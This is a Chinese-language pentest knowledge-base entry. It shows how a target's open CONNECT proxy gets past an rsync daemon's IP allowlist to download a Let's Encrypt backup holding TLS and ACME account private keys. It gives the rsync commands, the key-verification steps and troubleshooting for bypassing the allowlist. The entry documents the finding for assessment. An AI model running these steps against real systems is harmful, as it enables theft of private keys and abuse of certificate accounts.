# rsync daemon 受信源可读 letsencrypt 模块 → 整份 /etc/letsencrypt 备份

## 0. 结论
873/tcp 上的 rsync daemon 暴露了两个模块：`cdn`、`letsencrypt`。其中 `letsencrypt` 模块根存放着运维直接打包的 `/etc/letsencrypt` 备份 `lets.zip`（521,657 B / 426 条目），内容为：

- `live/<DOMAIN>/{privkey,cert,chain,fullchain}.pem` 三套站点证书（含私钥）
- `archive/<DOMAIN>/privkey1-3.pem` 历史版本私钥
- `keys/*.pem` 171 个历史私钥
- `accounts/acme-v02.api.letsencrypt.org/directory/<hash>/private_key.json` —— ACME 账户私钥（账户 URI `.../acct/2628162827`）
- `cli.ini` / `options-ssl-nginx.conf` / `ssl-dhparams.pem` / `csr/` / `renewal/`

直连同一 873 端口时 daemon 返回 `@ERROR: access denied to letsencrypt from UNKNOWN`——**不是匿名可读，而是 hosts allow 的受信源放行**。本例通过目标自建的无认证 CONNECT 代理（出口即目标主机自身 IP）进入，因此被当作受信源（代理本身见 KB 844）。

## 1. 前置条件
1. 一个出口落在目标受信源上的 HTTP CONNECT 代理（或任何能让 rsync daemon 看到受信源 IP 的跳点）。
2. rsync 客户端；实测 Windows + cygwin rsync 3.3.0。
3. 全程只读：只 --list-only 与下载，不 --delete、不 upload。

## 2. 复现步骤

```bash
# 代理经环境变量交给 rsync；不要用 --address（经代理会卡死）
export RSYNC_PROXY=<PROXY_IP>:18443

# 2.1 列模块
rsync --list-only rsync://<RSYNC_HOST>:873/
#   直连同一命令的负面对照：@ERROR: access denied to ... from UNKNOWN

# 2.2 列模块根
rsync --list-only rsync://<RSYNC_HOST>:873/letsencrypt/
#   live(040700)  csr/  renewal/  archive/  keys/  accounts/
#   cli.ini  options-ssl-nginx.conf  ssl-dhparams.pem  lets.zip  521657

# 2.3 取回整包（关键参数：默认管线会 0 字节停滞）
rsync --no-compress --whole-file --inplace --partial --protocol=31 --timeout=180 \
      rsync://<RSYNC_HOST>:873/letsencrypt/lets.zip .

unzip -l lets.zip | head -50
```

## 3. 判据

### 3.1 通道真伪（缺一不可）
- `--list-only` 能列出模块名与文件条目（有 `lets.zip` 及其字节数）；
- 下载后本地文件大小与列表中的 size 一致（本例 521,657 B）；
- 直连同端口应返回 `@ERROR: access denied ... from UNKNOWN`——这条负对照证明「放行是源 IP 白名单」，不是 daemon 全开。

### 3.2 私钥真伪（必做，不要拿占位文件交差）
```bash
# 私钥导出的公钥 == 同包 cert.pem 的公钥，才算真实私钥
openssl pkey -in live/<DOMAIN>/privkey.pem -pubout | openssl sha256
openssl x509 -in live/<DOMAIN>/cert.pem -pubkey -noout | openssl sha256
```
三套站点逐一对齐（本例 uploads.<D1>、uploads.<D2>、cdn.<D3> 全部一致）。

### 3.3 影响边界（照抄，别过度声称）
- 该备份生成于 2026-02-04（`creation_host` 为打包机），三套 live 证书 2026-04 到期；
- 用当前生产 vhost（本例 9 个，均为 2026-10 签发）的 SPKI 与 184 个泄露私钥逐一比对 → **零匹配**，故「用泄露私钥冒充当前 HTTPS」不成立；
- 仍成立的两条：① ACME 账户私钥仍有效，可对该账户做签名操作（枚举 order/authorization、吊销该账户签发的证书）；② 历史证书私钥 + 同机静态 RSA 套件（见「弱 TLS 配置」条目）叠加后，可解密当年抓到的该站点流量。

## 4. 常见失败原因
| 现象 | 原因 | 处理 |
|---|---|---|
| `@ERROR: access denied to letsencrypt from UNKNOWN` | 源 IP 不在 daemon hosts allow 内 | 换能落到受信源的出口（目标自建代理/白名单跳板），不要判「模块不存在」 |
| 传输长期 0 字节 / 卡住 | 默认 rsync 管线与 daemon 协商问题 | `--no-compress --whole-file --inplace --partial --protocol=31 --timeout=180` |
| 经代理立即卡死 | 客户端绑了源地址 | 去掉 `--address`，让代理决定源 IP |
| `live` 目录列不出内容（040700） | 目录权限限制 | 正常，内容在 `lets.zip` 里 |
| Windows 原生 rsync 报错 | 路径/编码不兼容 | 用 cygwin 或 MSYS2 的 rsync |